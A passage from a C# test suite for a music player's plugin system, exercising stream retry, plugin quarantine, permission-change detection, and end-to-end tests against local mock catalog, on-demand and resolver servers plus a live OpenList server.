                if (media.Url.AbsolutePath.EndsWith("/2", StringComparison.Ordinal))
                    throw new WebDavException("RequestFailed", HttpStatusCode.Forbidden);
                var msg = new HttpResponseMessage(HttpStatusCode.OK);
                return Task.FromResult(new WebDavResponse(msg, new MemoryStream([1, 2, 3]), new SemaphoreSlim(0, 1), null));
            },
            clock: fakeClock);

        // First open resolves (#1)
        await using (await opener.OpenAsync(0, 2, true, CancellationToken.None)) { }
        Assert(resolveCount == 1, "Expected 1st resolve.");

        // Second open within lifetime reuses cache (#1)
        await using (await opener.OpenAsync(0, 2, true, CancellationToken.None)) { }
        Assert(resolveCount == 1, "Expected cached stream reuse.");

        // Advance past 30s lead time -> triggers pre-expiry refresh (#2), which returns 403 -> triggers 1 transparent retry (#3)!
        fakeClock.Advance(TimeSpan.FromSeconds(40));
        await using (await opener.OpenAsync(0, 2, true, CancellationToken.None)) { }
        Assert(resolveCount == 3, $"Expected pre-expiry (#2) + 403 retry (#3), got {resolveCount}.");

        Console.WriteLine("PASS ExpiringStreamOpener pre-expiry refresh & 403 transparent retry");
    }

    private static async Task TestQuarantineAndPermissionDriftAsync(string tempRoot)
    {
        string stateDir = Path.Combine(tempRoot, "state");
        var store = new SourcePluginQuarantineStore(stateDir);

        // Crash probe recovery
        store.BeginProbe("crash.plugin", "v3:first");
        var crashed = store.CheckPreviousCrashOnStartup();
        Assert(crashed is { PluginId: "crash.plugin", ContentHash: "v3:first" }, "Startup crash detection failed.");
        Assert(store.IsQuarantined("crash.plugin", "v3:first", out _), "Crashed plugin hash should be quarantined.");
        Assert(!store.IsQuarantined("crash.plugin", "v3:replacement", out _), "Updated execution hash should auto-unquarantine.");

        // Permission drift triggers PendingPermissionReview
        var registry = new MusicSourceProviderRegistry();
        var original = new MusicSourceProviderDescriptor(
            "perm.plugin", false, MusicSourceProviderStatus.Ready, "1.0.0", "test", "\uE753", SourceCatalogMode.Catalog,
            new Dictionary<string, string> { ["default"] = "Perm Plugin" },
            new Dictionary<string, string>(),
            new MusicSourcePermissions(true, false, ["api.a.example"], false, []),
            new MusicSourceProviderCapabilities(), []);
        var expanded = original with
        {
            Permissions = new MusicSourcePermissions(true, false, ["api.a.example", "api.b.example"], false, [])
        };

        var savedSource = new WebDavSource
        {
            Id = 5,
            Kind = RemoteSourceKind.Plugin,
            ProviderId = "perm.plugin",
            ApprovedPermissionsHash = original.PermissionsHash
        };
        registry.ReplacePlugins([original], new Dictionary<string, IMusicSourceProvider>(), new HashSet<string> { "perm.plugin" });
        Assert(registry.GetSourceHealth(savedSource) == SourcePluginHealthState.Ready, "Matching permissions hash should be Ready.");

        registry.ReplacePlugins([expanded], new Dictionary<string, IMusicSourceProvider>(), new HashSet<string> { "perm.plugin" });
        Assert(registry.GetSourceHealth(savedSource) == SourcePluginHealthState.PendingPermissionReview, "Changed permissions hash must trigger PendingPermissionReview.");

        // Plugin removed -> PluginMissing
        registry.ReplacePlugins([], new Dictionary<string, IMusicSourceProvider>(), new HashSet<string> { "perm.plugin" });
        Assert(registry.GetSourceHealth(savedSource) == SourcePluginHealthState.PluginMissing, "Removed plugin must report PluginMissing.");

        await Task.CompletedTask;
        Console.WriteLine("PASS Quarantine crash recovery, execution hash unquarantine, and permission drift detection");
    }

    private static async Task TestMockCatalogPluginEndToEndAsync(string tempRoot)
    {
        var builder = WebApplication.CreateBuilder();
        builder.WebHost.UseUrls("http://127.0.0.1:0");
        await using var app = builder.Build();

        byte[] audioBytes = new byte[4096];
        for (int i = 0; i < audioBytes.Length; i++) audioBytes[i] = (byte)(i % 251);
        const string strongEtag = "\"mock-etag-v1\"";

        app.MapPost("/login", () => Results.Content("{\"token\":\"tok-1\",\"user\":\"u1\"}", "application/json"));
        app.MapGet("/ping", (HttpContext ctx) => ctx.Request.Headers.Authorization == "Bearer tok-1" ? Results.Content("{\"ok\":true}", "application/json") : Results.Unauthorized());
        app.MapGet("/tracks", (int page) => page == 1
            ? Results.Content($$"""{"items":[{"id":"t1","title":"Catalog Song 1","artist":"Artist A","album":"Album A","length":{{audioBytes.Length}},"etag":"\"mock-etag-v1\""}],"next":"2"}""", "application/json")
            : Results.Content($$"""{"items":[{"id":"t2","title":"Catalog Song 2","artist":"Artist B","album":"Album B","length":{{audioBytes.Length}},"etag":"\"mock-etag-v1\""}],"next":null}""", "application/json"));
        app.MapGet("/lyrics/{id}", (string id) => Results.Text("[00:00.00]Lyrics for " + id));
        app.MapGet("/audio/{id}", (HttpContext ctx) =>
        {
            ctx.Response.Headers.ETag = strongEtag;
            ctx.Response.Headers.AcceptRanges = "bytes";
            string range = ctx.Request.Headers.Range.ToString();
            if (range.StartsWith("bytes=", StringComparison.Ordinal))
            {
                string[] parts = range[6..].Split('-');
                int start = int.Parse(parts[0]);
                int end = parts.Length > 1 && parts[1].Length > 0 ? Math.Min(int.Parse(parts[1]), audioBytes.Length - 1) : audioBytes.Length - 1;
                ctx.Response.StatusCode = 206;
                ctx.Response.Headers.ContentRange = $"bytes {start}-{end}/{audioBytes.Length}";
                return Results.Bytes(audioBytes[start..(end + 1)], "audio/flac");
            }
            return Results.Bytes(audioBytes, "audio/flac");
        });
        await app.StartAsync();
        string baseUrl = app.Urls.First();

        string pluginDir = Path.Combine(tempRoot, "mockcat", "mock.catalog");
        Directory.CreateDirectory(pluginDir);
        File.WriteAllText(Path.Combine(pluginDir, "manifest.json"), """
        {
          "schemaVersion": 3,
          "minHostVersion": "1.5.0",
          "id": "mock.catalog",
          "version": "1.0.0",
          "name": { "default": "Mock Catalog" },
          "entry": "source.js",
          "catalogMode": "catalog",
          "permissions": { "usesUserBaseUri": true, "allowPrivateNetwork": true },
          "capabilities": { "covers": false, "lyrics": true }
        }
        """);
        File.WriteAllText(Path.Combine(pluginDir, "source.js"), """
            export async function authenticate(ctx) {
              const res = await ctx.http.request({ method: 'POST', url: ctx.baseUri + 'login' });
              const d = JSON.parse(res.text);
              return { accountId: d.user, token: d.token };
            }
            export async function probe(ctx, input) {
              const res = await ctx.http.request({ method: 'GET', url: ctx.baseUri + 'ping', headers: { Authorization: 'Bearer ' + input.session.token } });
              if (!res.ok) ctx.fail('AuthenticationFailed');
              return { ok: true };
            }
            export async function enumerateCatalog(ctx, input) {
              const page = input.cursor ? Number(input.cursor) : 1;
              const res = await ctx.http.request({ method: 'GET', url: ctx.baseUri + 'tracks?page=' + page });
              const d = JSON.parse(res.text);
              return {
                tracks: d.items.map(t => ({ id: t.id, title: t.title, artist: t.artist, album: t.album, extension: 'flac', length: t.length, etag: t.etag })),
                nextCursor: d.next
              };
            }
            export async function resolveStream(ctx, input) {
              return { url: ctx.baseUri + 'audio/' + input.trackId, canSeek: true, etag: '"mock-etag-v1"', followRedirects: false };
            }
            export async function readLyrics(ctx, input) {
              const res = await ctx.http.request({ method: 'GET', url: ctx.baseUri + 'lyrics/' + input.trackId });
              return { candidates: [res.text] };
            }
        """);

        var scanner = new SourcePluginScanner(new Version(2, 0, 0, 0));
        var payload = scanner.Scan(Path.Combine(tempRoot, "mockcat")).Payloads["mock.catalog"];
        using var proxy = new HostHttpProxy();
        using var pool = new JintPluginRuntimePool(proxy, NullLogger.Instance);
        var provider = new JintMusicSourceProvider(payload, pool, proxy);

        var source = new WebDavSource { Id = 42, Kind = RemoteSourceKind.Plugin, ProviderId = "mock.catalog", BaseUri = baseUrl + "/",
            ApprovedPermissionsHash = provider.Descriptor.PermissionsHash };
        var connCtx = new SourceConnectionContext(source, new Dictionary<string, string>(), new Dictionary<string, string>(), "dev", "en");

        var session = await provider.AuthenticateAsync(connCtx, CancellationToken.None);
        await provider.ProbeAsync(session, CancellationToken.None);

        var tracks = new List<CatalogTrack>();
        await foreach (var t in provider.EnumerateAsync(session, CancellationToken.None)) tracks.Add(t);
        Assert(tracks.Count == 2 && tracks[0].Title == "Catalog Song 1" && tracks[1].Title == "Catalog Song 2", "Expected 2 paginated catalog tracks.");

        var lyrics = await provider.ReadLyricsAsync(session, "t1", CancellationToken.None);
        Assert(lyrics.Count == 1 && lyrics[0].Contains("Lyrics for t1"), "Expected plugin lyrics.");

        // Verify RemoteAudioCache + RemoteReadSession Range playback + offline replay after server stops!
        var audioCache = new RemoteAudioCache();
        string cacheDir = Path.Combine(tempRoot, "audio-cache");
        audioCache.Configure(true, cacheDir, 1024L * 1024 * 1024);
        var entry = new WebDavEntry("t1", "t1.flac", false, audioBytes.Length, strongEtag, null);
        var opener = provider.CreateAudioOpener(_ => Task.FromResult(session), () => { }, "t1");
        await using (var sequential = await RemoteReadSession.CreateAsync(
            (_, _, _, _) => throw new Exception("Sequential streams must not probe Range"), entry, audioCache,
            "no-seek", probeRange: false, default))
            Assert(!sequential.CanSeek && sequential.Entry.Length > 0, "Explicit sequential stream must stay sequential.");
        await using (var readSession = await RemoteReadSession.CreateAsync(opener, entry, audioCache, "remote://42/t1", probeRange: true, CancellationToken.None))
        {
            readSession.SetPlaying(true);
            byte[] buf = new byte[audioBytes.Length];
            int total = 0;
            while (total < buf.Length)
            {
                int n = await readSession.ReadAsync(buf.AsMemory(total), total, CancellationToken.None);
                if (n == 0) break;
                total += n;
            }
            Assert(total == audioBytes.Length && buf.AsSpan().SequenceEqual(audioBytes), "Streamed bytes mismatch.");
        }
        Assert(audioCache.HasCompleteFile("remote://42/t1", entry), "Expected complete audio cache file after session commit.");

        // Now STOP the mock server and verify cache-only offline playback succeeds even with an opener that throws PluginMissing!
        await app.StopAsync();
        Func<long?, long?, bool, CancellationToken, Task<WebDavResponse>> missingPluginOpener = (_, _, _, _) => throw new WebDavException("PluginMissing");
        await using (var offlineSession = await RemoteReadSession.CreateAsync(missingPluginOpener, entry, audioCache, "remote://42/t1", probeRange: true, CancellationToken.None, cacheOnly: true))
        {
            Assert(offlineSession.HasCompleteCache, "Offline session should use complete cache.");
            byte[] buf = new byte[512];
            int n = await offlineSession.ReadAsync(buf.AsMemory(), 1024, CancellationToken.None);
            Assert(n == 512 && buf.AsSpan().SequenceEqual(audioBytes.AsSpan(1024, 512)), "Offline cached seek read mismatch.");
        }

        Console.WriteLine("PASS Catalog plugin E2E (auth, probe, paginated enumerate, lyrics, Range playback, disk cache, offline playback after plugin removal)");
    }

    private static async Task TestLiveOpenListPluginAsync(string tempRoot, string repoRoot, string openListUrl, string user, string pass, string? musicDir)
    {
        string sampleDir = Path.Combine(repoRoot, "docs", "SourcePluginSamples");
        Assert(Directory.Exists(Path.Combine(sampleDir, "openlist")), $"OpenList sample plugin not found under {sampleDir}");

        var scanner = new SourcePluginScanner(new Version(2, 0, 0, 0));
        var scan = scanner.Scan(sampleDir);
        Assert(scan.Payloads.TryGetValue("openlist", out var payload), "Failed to scan/prepare official openlist sample plugin.");

        using var proxy = new HostHttpProxy();
        using var pool = new JintPluginRuntimePool(proxy, NullLogger.Instance);
        var provider = new JintMusicSourceProvider(payload!, pool, proxy);

        string normalizedUrl = WebDavTransport.NormalizeRoot(openListUrl).AbsoluteUri;
        var source = new WebDavSource { Id = 99, Kind = RemoteSourceKind.Plugin, ProviderId = "openlist", BaseUri = normalizedUrl,
            ApprovedPermissionsHash = provider.Descriptor.PermissionsHash };

        // Negative auth check: wrong password must fail with AuthenticationFailed
        var badCtx = new SourceConnectionContext(
            source,
            new Dictionary<string, string> { ["baseUri"] = normalizedUrl, ["authMode"] = "password", ["username"] = user },
            new Dictionary<string, string> { ["password"] = "WrongPassword!000" },
            "dev-openlist",
            "zh-CN");
        await AssertThrowsCodeAsync(() => provider.AuthenticateAsync(badCtx, CancellationToken.None), "AuthenticationFailed", "OpenList wrong password");

        // Positive login + probe
        var goodCtx = new SourceConnectionContext(
            source,
            new Dictionary<string, string> { ["baseUri"] = normalizedUrl, ["authMode"] = "password", ["username"] = user },
            new Dictionary<string, string> { ["password"] = pass },
            "dev-openlist",
            "zh-CN");
        var session = await provider.AuthenticateAsync(goodCtx, CancellationToken.None);
        Assert(!string.IsNullOrWhiteSpace(session.Authorization), "Expected JWT token from OpenList login.");
        await provider.ProbeAsync(session, CancellationToken.None);

        // Recursive tree walk under /music
        var discoveredFiles = new Dictionary<string, RemoteTreeEntry>(StringComparer.Ordinal);
        var queue = new Queue<string>();
        queue.Enqueue("/music");
        while (queue.TryDequeue(out string? dir))
        {
            await foreach (var entry in provider.ListDirectoryAsync(session, dir, CancellationToken.None))
            {
                if (entry.IsDirectory) queue.Enqueue(entry.Path);
                else discoveredFiles[entry.Path] = entry;
            }
        }

        Assert(discoveredFiles.Keys.Any(k => k.EndsWith(".flac", StringComparison.OrdinalIgnoreCase)), "Expected FLAC track in OpenList /music.");
        Assert(discoveredFiles.Keys.Any(k => k.EndsWith(".mp3", StringComparison.OrdinalIgnoreCase)), "Expected MP3 track in OpenList /music.");
        Assert(discoveredFiles.Keys.Any(k => k.EndsWith(".wav", StringComparison.OrdinalIgnoreCase)), "Expected WAV track in OpenList /music.");
        Assert(discoveredFiles.Keys.Any(k => k.EndsWith(".lrc", StringComparison.OrdinalIgnoreCase)), "Expected sidecar LRC in OpenList /music.");
        Assert(discoveredFiles.Keys.Any(k => k.EndsWith("cover.jpg", StringComparison.OrdinalIgnoreCase)), "Expected cover.jpg in OpenList /music.");

        // Range read + full download integrity check on the Chinese-named FLAC file!
        var flacEntry = discoveredFiles.Values.First(e => e.Name.EndsWith(".flac", StringComparison.OrdinalIgnoreCase));
        var opener = provider.CreateAudioOpener(_ => Task.FromResult(session), () => { }, flacEntry.Path);

        // 1. 0-0 Range probe (verifies 206 Partial Content & Content-Range length)
        await using (var probeResp = await opener(0, 0, true, CancellationToken.None))
        {
            Assert(probeResp.Message.StatusCode == HttpStatusCode.PartialContent, $"Expected 206 Partial Content from OpenList, got {probeResp.Message.StatusCode}.");
            Assert(probeResp.Message.Content.Headers.ContentRange?.Length == flacEntry.Length, "Content-Range length mismatch.");
        }

        // 2. Mid-file Range seek via HttpRangeReadStream
        using (var rangeStream = new HttpRangeReadStream(opener, new WebDavEntry(flacEntry.Path, flacEntry.Name, false, flacEntry.Length, flacEntry.ETag, flacEntry.Modified), CancellationToken.None))
        {
            byte[] header = new byte[4];
            rangeStream.ReadExactly(header);
            Assert(Encoding.ASCII.GetString(header) == "fLaC", "FLAC magic header mismatch via HttpRangeReadStream.");

            rangeStream.Seek(1024, SeekOrigin.Begin);
            byte[] mid = new byte[256];
            rangeStream.ReadExactly(mid);
            if (!string.IsNullOrEmpty(musicDir))
            {
                string physical = Path.Combine(musicDir, "AlbumA", flacEntry.Name);
                if (File.Exists(physical))
                {
                    byte[] diskBytes = File.ReadAllBytes(physical);
                    Assert(diskBytes.AsSpan(1024, 256).SequenceEqual(mid), "OpenList Range seek bytes differ from physical file on disk.");
                }
            }
        }

        // 3. Read sidecar LRC file via ITreeSourceProvider.OpenFileAsync
        var lrcEntry = discoveredFiles.Values.First(e => e.Name.EndsWith(".lrc", StringComparison.OrdinalIgnoreCase) && !e.Name.Contains("_Translated"));
        await using (var lrcResp = await provider.OpenFileAsync(session, lrcEntry.Path, null, null, false, CancellationToken.None))
        {
            using var ms = new MemoryStream();
            await lrcResp.Stream.CopyToAsync(ms);
            string lrcText = Encoding.UTF8.GetString(ms.ToArray());
            Assert(lrcText.Contains("Hello OpenList Plugin"), "OpenList sidecar LRC content mismatch.");
        }

        Console.WriteLine($"PASS Live OpenList E2E ({openListUrl}): auth, negative auth, probe, recursive tree walk ({discoveredFiles.Count} files incl. CJK/JP), 206 Range seek, FLAC magic check, sidecar LRC");
    }

    private static async Task TestMockOnDemandAndResolverEndToEndAsync(string tempRoot)
    {
        // Spin up local mock HTTP server exercising browse, search, collection, track, quality stream, live radio, cover, lyrics, and metadata resolver.
        byte[] flacAudio = new byte[4096];
        Encoding.ASCII.GetBytes("fLaC").CopyTo(flacAudio, 0);
        for (int i = 4; i < flacAudio.Length; i++) flacAudio[i] = (byte)(i % 251);
        byte[] liveChunk = Encoding.ASCII.GetBytes("ID3-LIVE-RADIO-STREAM-PAYLOAD-0123456789");
        byte[] pngBytes = [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D];

        var builder = WebApplication.CreateBuilder();
        builder.WebHost.UseUrls("http://127.0.0.1:0");
        builder.Logging.ClearProviders();
        var app = builder.Build();

        app.MapGet("/health", () => Results.Content("""{"ok":true}""", "application/json"));
        app.MapGet("/api/health", () => Results.Content("""{"ok":true}""", "application/json"));
        app.MapGet("/api/browse", (string? nodeId, string? cursor) =>
        {
            if (string.IsNullOrEmpty(nodeId))
            {
                return Results.Content("""
                {
                  "title": "Mock Discover",
                  "sections": [
                    {
                      "id": "charts",
                      "title": "Top Charts",
                      "style": "shelf",
                      "moreNodeId": "charts_all",
                      "items": [
                        { "id": "trk-1", "kind": "track", "title": "Starlight", "artist": "Luna", "album": "Orbit", "durationMs": 215000, "coverId": "/api/cover/c1", "isPlayable": true, "qualities": ["128k", "flac"], "badges": ["FLAC"] },
                        { "id": "alb-1", "kind": "album", "title": "Orbit", "artist": "Luna", "coverId": "/api/cover/c1", "isPlayable": false }
                      ]
                    },
                    {
                      "id": "radio",
                      "title": "Live Radio",
                      "style": "shelf",
                      "items": [
                        { "id": "rad-1", "kind": "radio", "title": "Synthwave FM", "subtitle": "US · MP3 · 128k", "isPlayable": true, "isLiveStream": true, "bitRate": 128, "codec": "mp3", "badges": ["LIVE"] }
                      ]
                    }
                  ]
                }
                """, "application/json");
            }
            return Results.Content(cursor == "p2"
                ? """{"title":"All Charts","items":[{"id":"trk-2","kind":"track","title":"Nebula","artist":"Luna","isPlayable":true}],"nextCursor":null}"""
                : """{"title":"All Charts","items":[{"id":"trk-1","kind":"track","title":"Starlight","artist":"Luna","isPlayable":true}],"nextCursor":"p2"}""",
                "application/json");
        });

        var started = System.Threading.Channels.Channel.CreateBounded<bool>(1);
        app.MapGet("/api/suggest", async (string q, int limit, CancellationToken aborted) =>
        {
            if (q == "slow")
            {
                started.Writer.TryWrite(true);
                await Task.Delay(TimeSpan.FromSeconds(10), aborted);
            }
            return q == "星 &" && limit == 2
                ? Results.Text("""{"items":[null," ","  星 & Light ","星 & LIGHT","bad\nline","月","overflow"]}""", "application/json")
                : Results.BadRequest();
        });

        app.MapGet("/api/search", (string? q, string? kind, string? cursor) =>
        {
            if (kind == "radio")
            {
                return Results.Content("""{"items":[{"id":"rad-1","kind":"radio","title":"Synthwave FM","isPlayable":true,"isLiveStream":true}],"nextCursor":null}""", "application/json");
            }
            string safeQ = (q ?? "").Replace("\"", "");
            return Results.Content(cursor == "2"
                ? $$"""{"items":[{"id":"trk-2","kind":"track","title":"{{safeQ}} Part 2","artist":"Luna","album":"Orbit","durationMs":180000,"isPlayable":true}],"nextCursor":null,"totalHint":2}"""
                : $$"""{"items":[{"id":"trk-1","kind":"track","title":"{{safeQ}} Part 1","artist":"Luna","album":"Orbit","durationMs":180000,"isPlayable":true}],"nextCursor":"2","totalHint":2}""",
                "application/json");
        });

        app.MapGet("/api/collection", (string? id) => Results.Content($$"""
        {
          "meta": { "id": "{{(id ?? "alb-1").Replace("\"", "")}}", "kind": "album", "title": "Orbit", "subtitle": "Luna", "coverId": "/api/cover/c1", "isPlayable": false },
          "tracks": [
            { "id": "trk-1", "kind": "track", "title": "Starlight", "artist": "Luna", "album": "Orbit", "durationMs": 215000, "isPlayable": true },
            { "id": "trk-2", "kind": "track", "title": "Nebula", "artist": "Luna", "album": "Orbit", "durationMs": 198000, "isPlayable": true }
          ],
          "nextCursor": null
        }
        """, "application/json"));

        app.MapGet("/api/track/{id}", (string id) => Results.Content($$"""{"id":"{{id.Replace("\"", "")}}","kind":"track","title":"Starlight","artist":"Luna","album":"Orbit","durationMs":215000,"isPlayable":true}""", "application/json"));
        app.MapGet("/api/lyrics/{id}", (string id) => Results.Content($$"""{"candidates":["[00:00.00]Lyrics for {{id.Replace("\"", "")}}"]}""", "application/json"));
        app.MapGet("/api/cover/{id}", () => Results.Bytes(pngBytes, "image/png"));
        app.MapGet("/api/stream/{id}", (HttpContext ctx, string id, string? quality) =>
        {
            if (id == "rad-1")
            {
                ctx.Response.StatusCode = 200;
                ctx.Response.ContentType = "audio/mpeg";
                return ctx.Response.Body.WriteAsync(liveChunk).AsTask();
            }
            ctx.Response.Headers["X-Served-Quality"] = quality ?? "auto";
            ctx.Response.Headers.AcceptRanges = "bytes";
            string range = ctx.Request.Headers.Range.ToString();
            if (range.StartsWith("bytes=", StringComparison.Ordinal))
            {
                string[] parts = range[6..].Split('-');
                int start = int.Parse(parts[0]);
                int end = parts.Length > 1 && parts[1].Length > 0 ? Math.Min(int.Parse(parts[1]), flacAudio.Length - 1) : flacAudio.Length - 1;
                ctx.Response.StatusCode = 206;
                ctx.Response.Headers.ContentRange = $"bytes {start}-{end}/{flacAudio.Length}";
                return Results.Bytes(flacAudio[start..(end + 1)], "audio/flac").ExecuteAsync(ctx);
            }
            return Results.Bytes(flacAudio, "audio/flac").ExecuteAsync(ctx);
        });
        app.MapPost("/api/resolve", async (HttpContext ctx) =>
        {
            using var doc = await JsonDocument.ParseAsync(ctx.Request.Body);
            string title = doc.RootElement.GetProperty("title").GetString() ?? "";
            string quality = doc.RootElement.TryGetProperty("quality", out var qEl) ? qEl.GetString() ?? "320k" : "320k";
            if (!title.Contains("Starlight", StringComparison.OrdinalIgnoreCase))
                return Results.NotFound();
            string baseUri = $"{ctx.Request.Scheme}://{ctx.Request.Host}";
            return Results.Content($$"""{"url":"{{baseUri}}/api/stream/trk-1?quality={{quality}}","extension":"flac","quality":"{{quality}}","canSeek":true,"length":{{flacAudio.Length}},"expiresInSeconds":300}""", "application/json");
        });

        await app.StartAsync();
        try
        {
            string baseUrl = app.Urls.First();
            string pluginRoot = Path.Combine(tempRoot, "ondemand_e2e");
            string odDir = Path.Combine(pluginRoot, "mock.ondemand");
            Directory.CreateDirectory(odDir);
            File.WriteAllText(Path.Combine(odDir, "manifest.json"), """
            {
              "schemaVersion": 3,
              "minHostVersion": "1.5.0",
              "id": "mock.ondemand",
              "version": "1.0.0",
              "name": { "default": "Mock OnDemand" },
              "entry": "source.js",
              "catalogMode": "ondemand",
              "permissions": { "usesUserBaseUri": true, "allowPrivateNetwork": true },
              "capabilities": {
                "covers": true,
                "lyrics": true,
                "onDemand": { "searchTracks": true, "suggest": true, "searchAlbums": true, "browse": true, "liveStreams": true, "qualities": ["128k", "flac"] }
              }
            }
            """);
            File.WriteAllText(Path.Combine(odDir, "source.js"), """
            const base = i => (i.baseUri || '').replace(/\/+$/, '');
            async function getJson(ctx, url) {
              const r = await ctx.http.request({ method: 'GET', url });
              if (!r.ok) ctx.fail('RequestFailed');
              return JSON.parse(r.text);
            }
            export async function probe(ctx, input) { return await getJson(ctx, base(input) + '/api/health'); }
            export async function browse(ctx, input) {
              const parts = [];
              if (input.nodeId) parts.push('nodeId=' + encodeURIComponent(input.nodeId));
              if (input.cursor) parts.push('cursor=' + encodeURIComponent(input.cursor));
              const qs = parts.length > 0 ? '?' + parts.join('&') : '';
              return await getJson(ctx, base(input) + '/api/browse' + qs);
            }
            export async function search(ctx, input) {
              const q = `q=${encodeURIComponent(input.query || '')}&kind=${encodeURIComponent(input.kind || 'track')}&cursor=${encodeURIComponent(input.cursor || '')}`;
              return await getJson(ctx, base(input) + '/api/search?' + q);
            }
            export async function suggest(ctx, input) {
              if (input.query === 'malformed') return { items: [{}] };
              if (input.query === 'limit') return { items: [String(input.limit), 'x'.repeat(257)] };
              if (input.query === '星 &' && input.kind !== 'album') ctx.fail('InvalidAddress');
              return await getJson(ctx, base(input) + '/api/suggest?q=' + encodeURIComponent(input.query) + '&limit=' + input.limit);
            }
            export async function getCollection(ctx, input) {
              return await getJson(ctx, base(input) + '/api/collection?id=' + encodeURIComponent(input.collectionId));
            }
            export async function getTrack(ctx, input) {
              return await getJson(ctx, base(input) + '/api/track/' + encodeURIComponent(input.trackId));
            }
            export async function resolveStream(ctx, input) {
              const isLive = input.trackId === 'rad-1';
              const quality = input.preferredQuality || '320k';
              return {
                url: `${base(input)}/api/stream/${encodeURIComponent(input.trackId)}?quality=${encodeURIComponent(quality)}`,
                canSeek: !isLive,
                isLiveStream: isLive,
                extension: isLive ? 'mp3' : 'flac',
                quality
              };
            }
            export async function resolveCover(ctx, input) {
              return { url: `${base(input)}${input.coverId}` };
            }
            export async function readLyrics(ctx, input) {
              return await getJson(ctx, base(input) + '/api/lyrics/' + encodeURIComponent(input.trackId));
            }
            """);

            // A manifest must not offer typeahead if the plugin cannot search or lacks the declared export.
            string manifest = File.ReadAllText(Path.Combine(odDir, "manifest.json"));
            string script = File.ReadAllText(Path.Combine(odDir, "source.js"));
            foreach (string invalidId in new[] { "mock.no-search", "mock.no-export" })
            {
                string invalidDir = Directory.CreateDirectory(Path.Combine(pluginRoot, invalidId)).FullName;
                string invalidManifest = manifest.Replace("mock.ondemand", invalidId);
                if (invalidId == "mock.no-search")
                    invalidManifest = invalidManifest.Replace("\"searchTracks\": true", "\"searchTracks\": false")
                        .Replace("\"searchAlbums\": true", "\"searchAlbums\": false");
                File.WriteAllText(Path.Combine(invalidDir, "manifest.json"), invalidManifest);
                File.WriteAllText(Path.Combine(invalidDir, "source.js"), invalidId == "mock.no-search"
                    ? script
                    : script.Replace("function suggest(", "function unavailable("));
            }

            // Exercise the resolver contract independently of the installed examples.
            string resDir = Directory.CreateDirectory(Path.Combine(pluginRoot, "sample.stream-resolver")).FullName;
            File.WriteAllText(Path.Combine(resDir, "manifest.json"), """
                {
                  "schemaVersion": 3,
                  "minHostVersion": "1.5.0", "id": "sample.stream-resolver", "version": "1.0.0",
                  "name": { "default": "Test resolver" }, "entry": "source.js", "catalogMode": "resolver",
                  "permissions": { "usesUserBaseUri": true, "allowPrivateNetwork": true },
                  "capabilities": { "onDemand": { "urlResolver": true, "qualities": ["flac"] } }
                }
                """);
            File.WriteAllText(Path.Combine(resDir, "source.js"), """
                export async function probe(ctx, input) {
                  return ctx.http.request({ method: "GET", url: input.baseUri + "/health" });
                }
                export async function resolveByMetadata(ctx, input) {
                  const q = input.resolverQuery;
                  const response = await ctx.http.request({
                    method: "POST", url: input.baseUri + "/api/resolve", contentType: "application/json",
                    body: JSON.stringify({ ...q, quality: q.preferredQuality })
                  });
                  if (response.status === 404) return null;
                  return JSON.parse(response.text);
                }
                """);

            var scan = new SourcePluginScanner(new Version(2, 0, 0, 0)).Scan(pluginRoot);
            using var proxy = new HostHttpProxy();
            using var pool = new JintPluginRuntimePool(proxy, NullLogger.Instance);

            foreach (string invalidId in new[] { "mock.no-search", "mock.no-export" })
                Assert(scan.Descriptors.Any(d => d.Id == invalidId && d.Status == MusicSourceProviderStatus.ManifestInvalid),
                    $"Expected invalid suggestions manifest: {invalidId}");
            var odProvider = new JintMusicSourceProvider(scan.Payloads["mock.ondemand"], pool, proxy);
            var odSource = new WebDavSource { Id = 88, Kind = RemoteSourceKind.Plugin, ProviderId = "mock.ondemand", BaseUri = baseUrl, Enabled = true,
                ApprovedPermissionsHash = odProvider.Descriptor.PermissionsHash };
            var odCtx = new SourceConnectionContext(odSource, new Dictionary<string, string>(), new Dictionary<string, string>(), "dev", "en");

            // Authenticate (optional export omitted!) + Probe
            var odSession = await odProvider.AuthenticateAsync(odCtx, CancellationToken.None);
            await odProvider.ProbeAsync(odSession, CancellationToken.None);

            Assert(odProvider.Descriptor.Capabilities.EffectiveOnDemand.Suggest, "Suggestion capability lost in manifest.");
            Assert((await odProvider.SuggestAsync(odSession, " ", "track", 2, default)).Count == 0, "Empty input must not reach the network.");
            Assert((await odProvider.SuggestAsync(odSession, "limit", "track", 100, default)).SequenceEqual(["20"]),
                "Suggestion count or text length not bounded.");
            await AssertThrowsCodeAsync(() => odProvider.SuggestAsync(odSession, "malformed", "track", 2, default),
                "InvalidDirectoryResponse", "Malformed suggestions");

            // Abort three real HTTP waits. Typing quickly must not trip the fatal-failure threshold.
            for (int i = 0; i < 3; i++)
            {
                using var cancel = new CancellationTokenSource(TimeSpan.FromSeconds(5));
                var pending = odProvider.SuggestAsync(odSession, "slow", "track", 2, cancel.Token);
                await started.Reader.ReadAsync(cancel.Token);
                cancel.Cancel();
                try
                {
                    await pending;
                    throw new Exception("Cancelled suggestion request returned results.");
                }
                catch (OperationCanceledException) when (cancel.IsCancellationRequested) { }
            }
            var suggestions = await odProvider.SuggestAsync(odSession, " 星 & ", "album", 2, default);
            Assert(suggestions.SequenceEqual(["星 & Light", "月"]), "Suggestion cancellation, trimming, ordering or deduplication failed.");

            // Browse root sections + node pagination
            var rootBrowse = await odProvider.BrowseAsync(odSession, null, null, 20, CancellationToken.None);
            Assert(rootBrowse.Sections is { Count: 2 } && rootBrowse.Sections[0].Items.Count == 2 && rootBrowse.Sections[1].Items[0].IsLiveStream,
                "Root browse sections should include charts and live radio.");
            var nodePage1 = await odProvider.BrowseAsync(odSession, "charts_all", null, 20, CancellationToken.None);
            Assert(nodePage1.NextCursor == "p2", "Expected browse node cursor p2.");
            var nodePage2 = await odProvider.BrowseAsync(odSession, "charts_all", nodePage1.NextCursor, 20, CancellationToken.None);
            Assert(nodePage2.Items[0].Id == "trk-2" && nodePage2.NextCursor is null, "Expected second browse page.");

            // Search tracks (paginated) + search radio
            var search1 = await odProvider.SearchAsync(odSession, "Star", "track", null, 20, CancellationToken.None);
            Assert(search1.Items.Count == 1 && search1.NextCursor == "2" && search1.TotalHint == 2, "Expected search page 1.");
            var search2 = await odProvider.SearchAsync(odSession, "Star", "track", search1.NextCursor, 20, CancellationToken.None);
            Assert(search2.Items[0].Id == "trk-2" && search2.NextCursor is null, "Expected search page 2.");
            var radioSearch = await odProvider.SearchAsync(odSession, "Synth", "radio", null, 10, CancellationToken.None);
